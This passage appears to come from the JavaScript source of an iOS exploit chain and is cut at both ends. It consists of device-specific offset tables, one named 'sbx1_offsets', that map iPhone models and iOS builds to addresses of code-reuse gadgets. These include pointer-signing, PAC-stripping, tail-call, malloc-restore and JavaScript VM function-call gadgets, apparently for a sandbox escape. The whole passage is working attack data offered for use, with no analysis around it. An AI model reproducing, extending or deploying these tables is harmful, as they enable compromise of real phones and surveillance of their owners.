      tcall_RLG: 0x20dfda178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x2629b198cn,
      fcall_14_args_write_x8: 0x24d60b054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f8b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone17,1_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f28d150n,
      tcall_RLG: 0x20dfda178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x26229a98cn,
      fcall_14_args_write_x8: 0x24cefc054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f8b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone17,2_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f1202ecn,
      tcall_X0LG: 0x21f28d150n,
      tcall_RLG: 0x20dfda178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x26229a98cn,
      fcall_14_args_write_x8: 0x24cefc054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb902cn,
      transformSurface_gadget: 0x2103f8b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone17,3_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f11c2ecn,
      tcall_X0LG: 0x21f289150n,
      tcall_RLG: 0x20dfd6178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x261ef698cn,
      fcall_14_args_write_x8: 0x24cef8054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb502cn,
      transformSurface_gadget: 0x2103f4b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone17,4_22F76": {
      malloc_restore_2_gadget: 0x1a9a3f6c8n,
      dyld_signPointer_gadget: 0x1a9a710a4n,
      malloc_restore_0_gadget: 0x18fdb328cn,
      malloc_restore_1_gadget: 0x1caaa15c8n,
      malloc_restore_3_gadget: 0x190340d18n,
      self_loop: 0x1900f3d38n,
      tcall_CRLG: 0x23f11c2ecn,
      tcall_X0LG: 0x21f289150n,
      tcall_RLG: 0x20dfd6178n,
      tcall_CSSG: 0x1ad86ec3cn,
      tcall_DSSG: 0x1a9fbbb10n,
      tcall_DG: 0x1e06583f8n,
      _CFObjectCopyProperty: 0x18e5ba554n,
      load_x1x3x8: 0x261ef698cn,
      fcall_14_args_write_x8: 0x24cef8054n,
      _4_fcalls: 0x1c668cbf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecb0a60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29a0n,
      store_x0_x0: 0x1943533f4n,
      mov_x0_x22: 0x19415686cn,
      str_x1_x2: 0x1e6ce9b00n,
      add_x22_0x90: 0x23adb502cn,
      transformSurface_gadget: 0x2103f4b70n,
      xpac_gadget: 0x1b683ca08n
   },
   "iPhone17,5_22F76": {
      malloc_restore_2_gadget: 0x1a9a3b6c8n,
      dyld_signPointer_gadget: 0x1a9a6d0a4n,
      malloc_restore_0_gadget: 0x18fdaf28cn,
      malloc_restore_1_gadget: 0x1caa9d5c8n,
      malloc_restore_3_gadget: 0x19033cd18n,
      self_loop: 0x1900efd38n,
      tcall_CRLG: 0x23f1142ecn,
      tcall_X0LG: 0x21f281150n,
      tcall_RLG: 0x20dfce178n,
      tcall_CSSG: 0x1ad86ac3cn,
      tcall_DSSG: 0x1a9fb7b10n,
      tcall_DG: 0x1e06543f8n,
      _CFObjectCopyProperty: 0x18e5b6554n,
      load_x1x3x8: 0x261c6098cn,
      fcall_14_args_write_x8: 0x24cef0054n,
      _4_fcalls: 0x1c6688bf8n,
      jsvm_isNAN_fcall_gadget: 0x19ecaca60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9a0n,
      store_x0_x0: 0x19434f3f4n,
      mov_x0_x22: 0x19415286cn,
      str_x1_x2: 0x1e6ce5b00n,
      add_x22_0x90: 0x23adad02cn,
      transformSurface_gadget: 0x2103ecb70n,
      xpac_gadget: 0x1b683ca08n
   }
};

    sbx1_offsets = {
   "iPhone11,2_4_6_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23abc402cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c605ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260d4a98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef3e2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd46178n,
      tcall_X0LG: 0x21effe150n,
      transformSurface_gadget: 0x210164b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone11,8_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23ab9002cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c5d1ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260d3d98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef0a2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4a178n,
      tcall_X0LG: 0x21f002150n,
      transformSurface_gadget: 0x210168b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone12,1_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23ab9002cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c615ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260e2798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef0a2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4a178n,
      tcall_X0LG: 0x21f002150n,
      transformSurface_gadget: 0x210168b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone12,3_5_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23ab9002cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c615ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260e2798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ef0a2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4a178n,
      tcall_X0LG: 0x21f002150n,
      transformSurface_gadget: 0x210168b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone12,8_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23aab602cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c531ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x260d7398cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ee2c2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f00a150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone13,1_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9d302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c7f4ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2610ce98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed492ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f019150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone13,2_3_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9d702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c7f8ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26146998cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed4d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01d150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone13,4_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9d702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c7f8ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26146998cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed4d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01d150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,2_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9a302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c838ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26182798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed192ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01d150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,3_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9a302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c838ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26182798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed192ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01d150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,4_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a99f02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c834ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26149198cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed152ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f019150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,5_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a99f02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c834ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26149198cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed152ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd4e178n,
      tcall_X0LG: 0x21f019150n,
      transformSurface_gadget: 0x21016cb70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,6_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a91b02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c7acea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26144098cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ec912ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd52178n,
      tcall_X0LG: 0x21f01d150n,
      transformSurface_gadget: 0x210170b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,7_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9b302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c848ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26184d98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed292ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd62178n,
      tcall_X0LG: 0x21f02d150n,
      transformSurface_gadget: 0x210180b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone14,8_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9b302cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c848ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26184d98cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed292ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd62178n,
      tcall_X0LG: 0x21f02d150n,
      transformSurface_gadget: 0x210180b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone15,2_22G86": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c891ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261c4398cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6a178n,
      tcall_X0LG: 0x21f035150n,
      transformSurface_gadget: 0x210188b70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone15,3_22G86": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c891ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261c4398cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6a178n,
      tcall_X0LG: 0x21f035150n,
      transformSurface_gadget: 0x210188b70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone15,4_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9f702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c88dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2618e798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed6d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f031150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone15,5_22G86": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9f702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c88dea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2618e798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed6d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f031150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone16,1_22G86": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24d041ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x26243b98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
